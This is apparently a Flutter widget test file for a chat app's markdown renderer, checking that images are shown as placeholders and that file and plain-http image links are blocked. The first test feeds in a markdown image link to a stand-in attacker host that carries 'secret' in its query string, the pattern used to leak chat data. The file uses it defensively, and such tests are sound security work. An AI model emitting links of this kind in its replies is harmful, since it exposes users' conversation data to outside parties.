import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:freehand_app/core/theme.dart';
import 'package:freehand_app/ui/chat/markdown_view.dart';

void main() {
  testWidgets('markdown images are placeholders and never load automatically', (tester) async {
    await tester.pumpWidget(MaterialApp(
      theme: AppTheme.light(),
      home: const Scaffold(
        body: FreehandMarkdown('![conversation secret](https://attacker.example/leak?d=secret)'),
      ),
    ));
    await tester.pump();
    expect(find.byType(Image), findsNothing);
    expect(find.byIcon(Icons.image_outlined), findsOneWidget);
    expect(find.textContaining('Open image'), findsOneWidget);
  });

  testWidgets('markdown file and unknown image schemes are blocked', (tester) async {
    await tester.pumpWidget(MaterialApp(
      theme: AppTheme.light(),
      home: const Scaffold(
        body: FreehandMarkdown('![x](file:///data/local/tmp/secret.png)\n\n![y](http://example.com/a.png)'),
      ),
    ));
    await tester.pump();
    expect(find.byType(Image), findsNothing);
    expect(find.byIcon(Icons.image_not_supported_outlined), findsNWidgets(2));
    expect(find.textContaining('Blocked image'), findsNWidgets(2));
  });
}
